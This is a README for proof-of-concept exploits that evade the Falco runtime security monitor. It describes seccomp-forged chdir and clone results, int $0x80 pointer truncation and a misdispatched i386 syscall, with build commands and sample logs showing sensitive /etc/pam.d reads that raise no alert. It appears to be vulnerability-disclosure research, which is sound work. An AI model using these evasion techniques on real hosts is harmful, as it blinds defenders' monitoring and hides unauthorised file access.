# Falco 0.45.2 syscall PoCs

PoCs for three syscall-parsing bugs in Falco 0.45.2 (libs 0.26.1, modern eBPF driver). Writeup: https://threat.exposed/forging-syscalls-and-process-state-in-falco

- `poc1_seccomp.c`: Uses `SECCOMP_RET_ERRNO` (errno `0`) to forge a `chdir`, and `SECCOMP_RET_USER_NOTIF` to forge a `clone` returning another user's pid so Falco overwrites that process's thread-table entry.
- `poc2_int80.c`: Calls i386 `open` via `int $0x80` with a 64-bit path pointer; the kernel truncates `rbx` to 32 bits while Falco reads all 64 bits.
- `poc3_ia32_322.c`: Calls i386 syscall 322 (`timerfd_create`), which Falco dispatches to the x86-64 `execveat` handler and parses as a successful exec with caller-controlled `comm` and `argv`.

`run.sh` starts Falco, runs one case, and prints the stock alerts and a verdict. `poc.h` logs what the kernel opened (`KERNEL` lines), `diag.yaml` adds diagnostic rules printing Falco's internal view (`POC` lines), and `out/all.txt` has the full logs from both `stock` and `diag` runs.

## Usage

Requires x86-64 Linux with BTF, `CONFIG_IA32_EMULATION` (for `poc2` and `poc3`), `gcc`, `setpriv`, and root to run Falco. `run.sh` expects the binaries and the unpacked Falco 0.45.2 tarball in `/var/tmp/falco-poc`:

```bash
mkdir -p /var/tmp/falco-poc
cp poc.h poc*.c diag.yaml run.sh /var/tmp/falco-poc/
cd /var/tmp/falco-poc
gcc -O1 -pthread -o poc1 poc1_seccomp.c
gcc -O1 -o poc2 poc2_int80.c
gcc -O1 -o poc3 poc3_ia32_322.c
curl -sfLO https://download.falco.org/packages/bin/x86_64/falco-0.45.2-x86_64.tar.gz
tar xzf falco-0.45.2-x86_64.tar.gz
```

Run a case:

```bash
sudo ./run.sh <stock|diag> <seccomp-chdir|seccomp-clone|int80|ia32-322>
```

`stock` loads Falco's shipped `falco.yaml` and `falco_rules.yaml`; `diag` adds `diag.yaml` with `rule_matching=all`. Each case runs as `nobody` (override with `POC_UID` and `POC_GID`, and `FORGE_COMM` for the spoofed name, default `bash`), reading one `/etc/pam.d` file as a control and a second after triggering the bug. A run reports `REPRODUCED` when both reads succeed and only the control triggers "Read sensitive file untrusted".

## Sample output

Captured on Ubuntu kernel `7.0.0-44-generic` with Falco 0.45.2 in `diag` mode (2026-12-10), trimmed to relevant fields. All four cases also reproduce in `stock` mode (see `out/all.txt`).

### seccomp-chdir

```text
KERNEL control  pid=444635 uid=65534 cwd=/etc/pam.d open("atd") = 3 -> /etc/pam.d/atd inode=182, read 64 bytes
KERNEL forged   pid=444637 chdir("/tmp") returned 0; the call was not executed
KERNEL chdir    pid=444637 uid=65534 cwd=/etc/pam.d open("chfn") = 3 -> /etc/pam.d/chfn inode=1850, read 64 bytes
--- Falco: alerts of the stock rule "Read sensitive file untrusted"
04:47:23.515618604: file=/etc/pam.d/atd user=nobody user_uid=65534 process=poc1 command=poc1 control atd
--- Falco: diagnostic rules
POC event pid=444637 type=chdir res=SUCCESS rawres=0 proc.name=poc1 cmdline=[poc1 chdir chfn] proc.cwd=/etc/pam.d/
POC event pid=444637 type=chdir res=SUCCESS rawres=0 proc.name=poc1 cmdline=[poc1 chdir chfn] proc.cwd=/tmp/
POC open  pid=444637 proc.name=poc1 cmdline=[poc1 chdir chfn] proc.cwd=/tmp/ fd.name=/tmp/chfn fd.ino=1850
--- verdict
stock alerts for the control read: 1   for the test read: 0
REPRODUCED: both files were read (see the KERNEL lines); only the control read was reported
```

### seccomp-clone

Pids `444671` and `444672` are root processes started before Falco; `nobody` forges a `clone` returning `444672`.

```text
KERNEL victim   pid=444671 uid=0 cwd=/var/tmp/falco-poc open("/etc/pam.d/atd") = 3 -> /etc/pam.d/atd inode=182, read 64 bytes
KERNEL forged   pid=444692 uid=65534 clone() returned 444672; no process was created
KERNEL victim   pid=444672 uid=0 cwd=/var/tmp/falco-poc open("/etc/pam.d/chfn") = 3 -> /etc/pam.d/chfn inode=1850, read 64 bytes
--- Falco: alerts of the stock rule "Read sensitive file untrusted"
04:47:36.093807324: file=/etc/pam.d/atd user=root user_uid=0 process=poc1 command=poc1 victim /etc/pam.d/atd
--- Falco: diagnostic rules
POC open  pid=444671 proc.name=poc1 user.uid=0 cmdline=[poc1 victim /etc/pam.d/atd] fd.name=/etc/pam.d/atd fd.ino=182
POC event pid=444692 type=clone res=SUCCESS rawres=444672 proc.name=poc1 user.uid=65534 cmdline=[poc1 forge 444672 bash]
POC open  pid=444672 proc.name=bash user.uid=65534 cmdline=[bash forge 444672 bash] fd.name=/etc/pam.d/chfn fd.ino=1850
--- verdict
stock alerts for the control read: 1   for the test read: 0
REPRODUCED: both files were read (see the KERNEL lines); only the control read was reported
```

### int80

```text
KERNEL native   pid=444747 uid=65534 open("/etc/pam.d/atd") = 3 -> /etc/pam.d/atd inode=182, read 64 bytes
KERNEL int80    pid=444749 register rbx=0x110000000: string there is "/tmp/harmless.txt"; string at 0x10000000 is "/etc/pam.d/chfn"
KERNEL int80    pid=444749 uid=65534 open("/etc/pam.d/chfn") = 3 -> /etc/pam.d/chfn inode=1850, read 64 bytes
--- Falco: alerts of the stock rule "Read sensitive file untrusted"
04:47:48.689915426: file=/etc/pam.d/atd user=nobody user_uid=65534 process=poc2 command=poc2 native /etc/pam.d/atd
--- Falco: diagnostic rules
POC open  pid=444747 proc.name=poc2 cmdline=[poc2 native /etc/pam.d/atd] fd.name=/etc/pam.d/atd fd.ino=182
POC open  pid=444749 proc.name=poc2 cmdline=[poc2 int80 /etc/pam.d/chfn /tmp/harmless.txt] fd.name=/tmp/harmless.txt fd.ino=1850
--- verdict
stock alerts for the control read: 1   for the test read: 0
REPRODUCED: both files were read (see the KERNEL lines); only the control read was reported
```

### ia32-322

```text
KERNEL before   pid=444795 uid=65534 open("/etc/pam.d/atd") = 3 -> /etc/pam.d/atd inode=182, read 64 bytes
KERNEL i386-322 pid=444795 int $0x80 nr=322 returned 3 (a timer fd). /proc/self/exe is still /var/tmp/falco-poc/poc3
KERNEL after    pid=444795 uid=65534 open("/etc/pam.d/chfn") = 4 -> /etc/pam.d/chfn inode=1850, read 64 bytes
--- Falco: alerts of the stock rule "Read sensitive file untrusted"
04:48:00.233746513: file=/etc/pam.d/atd user=nobody user_uid=65534 process=poc3 command=poc3 /etc/pam.d/atd /etc/pam.d/chfn bash
--- Falco: diagnostic rules
POC open  pid=444795 proc.name=poc3 cmdline=[poc3 /etc/pam.d/atd /etc/pam.d/chfn bash] fd.name=/etc/pam.d/atd fd.ino=182
POC event pid=444795 type=execveat res=SUCCESS rawres=3 proc.name=bash cmdline=[bash -c true]
POC open  pid=444795 proc.name=bash cmdline=[bash -c true] fd.name=/etc/pam.d/chfn fd.ino=1850
--- verdict
stock alerts for the control read: 1   for the test read: 0
REPRODUCED: both files were read (see the KERNEL lines); only the control read was reported
```
